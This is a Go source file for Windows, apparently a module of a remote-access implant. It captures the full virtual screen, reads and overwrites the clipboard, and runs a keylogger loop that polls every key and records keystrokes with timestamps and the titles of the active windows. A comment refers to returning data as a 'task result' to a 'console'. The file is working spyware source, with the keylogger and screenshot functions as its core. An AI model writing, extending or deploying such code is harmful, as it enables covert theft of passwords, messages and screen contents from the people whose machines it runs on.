//go:build windows
// +build windows

package main

import (
	"fmt"
	"image"
	"sync/atomic"
	"syscall"
	"time"
	"unicode/utf16"
	"unsafe"
)

func setDPIAware() {
	ret, _, _ := procSetProcessDpiAwareness.Call(uintptr(2))
	if ret != 0 {
		procSetProcessDPIAware.Call()
	}
	debugLog("DPI awareness set")
}

func getSystemMetrics(nIndex int32) int32 {
	ret, _, _ := procGetSystemMetrics.Call(uintptr(nIndex))
	return int32(ret)
}

func getDC(hwnd uintptr) uintptr {
	ret, _, _ := procGetDC.Call(hwnd)
	return ret
}

func releaseDC(hwnd, hdc uintptr) {
	procReleaseDC.Call(hwnd, hdc)
}

func getDeviceCaps(hdc uintptr, index int32) int32 {
	ret, _, _ := procGetDeviceCaps.Call(hdc, uintptr(index))
	return int32(ret)
}

func createCompatibleDC(hdc uintptr) uintptr {
	ret, _, _ := procCreateCompatibleDC.Call(hdc)
	return ret
}

func createCompatibleBitmap(hdc uintptr, w, h int32) uintptr {
	ret, _, _ := procCreateCompatibleBitmap.Call(hdc, uintptr(w), uintptr(h))
	return ret
}

func selectObject(hdc, obj uintptr) uintptr {
	ret, _, _ := procSelectObject.Call(hdc, obj)
	return ret
}

func bitBlt(hdcDest uintptr, x, y, w, h int32, hdcSrc uintptr, xSrc, ySrc int32, rop uint32) bool {
	ret, _, _ := procBitBlt.Call(
		hdcDest,
		uintptr(x), uintptr(y), uintptr(w), uintptr(h),
		hdcSrc,
		uintptr(xSrc), uintptr(ySrc),
		uintptr(rop),
	)
	return ret != 0
}

func getDIBits(hdc, hbmp uintptr, startScan, scanLines int32, bits unsafe.Pointer, bi *bitmapInfo, usage uint32) int32 {
	ret, _, _ := procGetDIBits.Call(
		hdc, hbmp,
		uintptr(startScan), uintptr(scanLines),
		uintptr(bits),
		uintptr(unsafe.Pointer(bi)),
		uintptr(usage),
	)
	return int32(ret)
}

func deleteDC(hdc uintptr) {
	procDeleteDC.Call(hdc)
}

func deleteObject(obj uintptr) {
	procDeleteObject.Call(obj)
}

func getVirtualScreen() (x, y, w, h int32) {
	x = getSystemMetrics(smXVirtualScreen)
	y = getSystemMetrics(smYVirtualScreen)
	w = getSystemMetrics(smCxVirtualScreen)
	h = getSystemMetrics(smCyVirtualScreen)
	if w <= 0 {
		w = getSystemMetrics(smCxScreen)
	}
	if h <= 0 {
		h = getSystemMetrics(smCyScreen)
	}
	return
}

func getActiveWindowTitle() string {
	hwnd, _, _ := procGetForegroundWindow.Call()
	if hwnd == 0 {
		return ""
	}
	buf := make([]uint16, 512)
	n, _, _ := procGetWindowTextW.Call(hwnd, uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
	if n == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:n])
}

func captureScreenRGBA() (*image.RGBA, error) {
	setDPIAware()

	x, y, w, h := getVirtualScreen()
	if w <= 0 || h <= 0 {
		return nil, fmt.Errorf("invalid virtual screen dimensions: %dx%d", w, h)
	}

	debugLog(fmt.Sprintf("virtual screen raw: x=%d y=%d w=%d h=%d", x, y, w, h))

	hdc := getDC(0)
	if hdc == 0 {
		return nil, fmt.Errorf("GetDC failed")
	}
	defer releaseDC(0, hdc)

	dpiX := getDeviceCaps(hdc, LOGPIXELSX)
	debugLog(fmt.Sprintf("DPI: %d, using virtual screen %dx%d", dpiX, w, h))

	hdcMem := createCompatibleDC(hdc)
	if hdcMem == 0 {
		return nil, fmt.Errorf("CreateCompatibleDC failed")
	}
	defer deleteDC(hdcMem)

	hbm := createCompatibleBitmap(hdc, w, h)
	if hbm == 0 {
		return nil, fmt.Errorf("CreateCompatibleBitmap failed")
	}
	defer deleteObject(hbm)

	oldObj := selectObject(hdcMem, hbm)
	defer selectObject(hdcMem, oldObj)

	if !bitBlt(hdcMem, 0, 0, w, h, hdc, x, y, SRCCOPY|CAPTUREBLT) {
		bitBlt(hdcMem, 0, 0, w, h, hdc, x, y, SRCCOPY)
	}

	var bi bitmapInfo
	bi.bmiHeader.biSize = uint32(unsafe.Sizeof(bi.bmiHeader))
	bi.bmiHeader.biWidth = w
	bi.bmiHeader.biHeight = -h
	bi.bmiHeader.biPlanes = 1
	bi.bmiHeader.biBitCount = 32
	bi.bmiHeader.biCompression = biRGB

	pixBuf := make([]byte, int64(w)*int64(h)*4)

	lines := getDIBits(hdcMem, hbm, 0, h, unsafe.Pointer(&pixBuf[0]), &bi, dibRGBColors)
	if lines <= 0 {
		return nil, fmt.Errorf("GetDIBits returned %d", lines)
	}

	for i := 0; i < len(pixBuf); i += 4 {
		pixBuf[i], pixBuf[i+2] = pixBuf[i+2], pixBuf[i]
		pixBuf[i+3] = 0xff
	}

	debugLog(fmt.Sprintf("screenshot captured %dx%d (%d bytes)", w, h, len(pixBuf)))

	return &image.RGBA{
		Pix:    pixBuf,
		Stride: int(w) * 4,
		Rect:   image.Rect(0, 0, int(w), int(h)),
	}, nil
}

var procGetAsyncKeyState = user32.NewProc("GetAsyncKeyState")

func getAsyncKeyState(vk int32) uint16 {
	ret, _, _ := procGetAsyncKeyState.Call(uintptr(vk))
	return uint16(ret)
}

func vkToString(vk int, shift bool) string {
	switch vk {
	case 0x08:
		return "[Backspace]"
	case 0x09:
		return "[Tab]"
	case 0x0D:
		return "[Enter]\n"
	case 0x1B:
		return "[Esc]"
	case 0x20:
		return " "
	case 0x2E:
		return "[Del]"
	case 0x25:
		return "[Left]"
	case 0x26:
		return "[Up]"
	case 0x27:
		return "[Right]"
	case 0x28:
		return "[Down]"
	case 0x5B, 0x5C:
		return "[Win]"
	}

	if vk >= 0x41 && vk <= 0x5A {
		if shift {
			return string(rune(vk))
		}
		return string(rune(vk + 0x20))
	}

	if vk >= 0x30 && vk <= 0x39 {
		if shift {
			shiftMap := map[int]string{0x30: ")", 0x31: "!", 0x32: "@", 0x33: "#", 0x34: "$", 0x35: "%", 0x36: "^", 0x37: "&", 0x38: "*", 0x39: "("}
			if s, ok := shiftMap[vk]; ok {
				return s
			}
		}
		return string(rune(vk))
	}

	if shift {
		shiftPunct := map[int]string{
			0xBA: ":", 0xBB: "+", 0xBC: "<", 0xBD: "_", 0xBE: ">", 0xBF: "?",
			0xC0: "~", 0xDB: "{", 0xDC: "|", 0xDD: "}", 0xDE: "\"",
		}
		if s, ok := shiftPunct[vk]; ok {
			return s
		}
	} else {
		punct := map[int]string{
			0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-", 0xBE: ".", 0xBF: "/",
			0xC0: "`", 0xDB: "[", 0xDC: "\\", 0xDD: "]", 0xDE: "'",
		}
		if s, ok := punct[vk]; ok {
			return s
		}
	}

	if vk >= 0x70 && vk <= 0x7B {
		return fmt.Sprintf("[F%d]", vk-0x6F)
	}

	return fmt.Sprintf("[0x%02X]", vk)
}

func keyloggerAvailable() error {
	return nil
}

func keyloggerLoop() {
	debugLog("keylogger goroutine started")
	var prev [256]uint16
	lastWindow := ""
	for atomic.LoadInt32(&keylogActive) == 1 {
		currentWindow := getActiveWindowTitle()
		if currentWindow != lastWindow {
			keylogMu.Lock()
			keylogBuffer.WriteString(fmt.Sprintf("\n[%s] [%s]\n",
				time.Now().Format("2006-01-02 15:04:05"), currentWindow))
			keylogMu.Unlock()
			lastWindow = currentWindow
		}

		for vk := 0; vk < 256; vk++ {
			state := getAsyncKeyState(int32(vk))
			if (state&0x8000) != 0 && (prev[vk]&0x8000) == 0 {
				shift := (getAsyncKeyState(0x10) & 0x8000) != 0
				ch := vkToString(vk, shift)
				keylogMu.Lock()
				keylogBuffer.WriteString(ch)
				keylogMu.Unlock()
			}
			prev[vk] = state
		}
		time.Sleep(12 * time.Millisecond)
	}
	debugLog("keylogger goroutine stopped")
}

// clipboardTextUTF16 decodes a NUL-terminated UTF-16LE clipboard buffer.
//
// Windows stores clipboard text as UTF-16; a code unit of 0 ends the string, and
// the trailing bytes of the global allocation are not part of it. Returned as a Go
// string (UTF-8), which is what the task result and the console expect.
func clipboardTextUTF16(ptr uintptr, size uintptr) string {
	if ptr == 0 || size < 2 {
		return ""
	}
	units := unsafe.Slice((*uint16)(unsafe.Pointer(ptr)), size/2)
	n := len(units)
	for i, u := range units {
		if u == 0 {
			n = i
			break
		}
	}
	return string(utf16.Decode(units[:n]))
}

// clipboardTextANSI converts a NUL-terminated CF_TEXT buffer to a Go string via the
// system ANSI code page. Only used when an application published no
// CF_UNICODETEXT; reading those bytes as if they were UTF-8 is the mojibake bug.
func clipboardTextANSI(ptr uintptr, size uintptr) string {
	if ptr == 0 || size == 0 {
		return ""
	}
	// -1 lets the API stop at the NUL terminator itself.
	need, _, _ := procMultiByteToWideChar.Call(cpACP, 0, ptr, ^uintptr(0), 0, 0)
	if need == 0 {
		return ""
	}
	buf := make([]uint16, need)
	written, _, _ := procMultiByteToWideChar.Call(cpACP, 0, ptr, ^uintptr(0),
		uintptr(unsafe.Pointer(&buf[0])), need)
	if written == 0 {
		return ""
	}
	return string(utf16.Decode(buf[:written]))
}

// clipboardReadFormat reads one clipboard format into a Go string.
func clipboardReadFormat(format uintptr) (string, bool) {
	h, _, _ := procGetClipboardData.Call(format)
	if h == 0 {
		return "", false
	}
	ptr, _, _ := procGlobalLock.Call(h)
	if ptr == 0 {
		return "", false
	}
	defer procGlobalUnlock.Call(h)
	size, _, _ := procGlobalSize.Call(h)
	if size == 0 {
		return "", false
	}
	if format == cfUnicodeText {
		return clipboardTextUTF16(ptr, size), true
	}
	return clipboardTextANSI(ptr, size), true
}

func clipboardGetWindows() (string, error) {
	ret, _, _ := procOpenClipboard.Call(0)
	if ret == 0 {
		return "", fmt.Errorf("open clipboard failed")
	}
	defer procCloseClipboard.Call()

	// CF_UNICODETEXT first: it is lossless for every script. CF_TEXT is the
	// last-resort fallback for a publisher that used the legacy format.
	if text, ok := clipboardReadFormat(cfUnicodeText); ok {
		return text, nil
	}
	if text, ok := clipboardReadFormat(cfText); ok {
		return text, nil
	}
	return "", fmt.Errorf("get clipboard data failed (maybe not text)")
}

func clipboardSetWindows(data string) error {
	ret, _, _ := procOpenClipboard.Call(0)
	if ret == 0 {
		return fmt.Errorf("open clipboard failed")
	}
	defer procCloseClipboard.Call()

	procEmptyClipboard.Call()

	// UTF-16LE with the mandatory NUL terminator; the allocation size is what
	// the receiving application trusts (GlobalSize), so it must be exact.
	units := utf16.Encode([]rune(data))
	size := (len(units) + 1) * 2
	hMem, _, _ := procGlobalAlloc.Call(gmemMoveable, uintptr(size))
	if hMem == 0 {
		return fmt.Errorf("global alloc failed")
	}
	ptr, _, _ := procGlobalLock.Call(hMem)
	if ptr == 0 {
		return fmt.Errorf("global lock failed")
	}
	dst := unsafe.Slice((*uint16)(unsafe.Pointer(ptr)), len(units)+1)
	copy(dst, units)
	dst[len(units)] = 0
	procGlobalUnlock.Call(hMem)

	if ret, _, _ := procSetClipboardData.Call(cfUnicodeText, hMem); ret == 0 {
		return fmt.Errorf("set clipboard data failed")
	}
	return nil
}
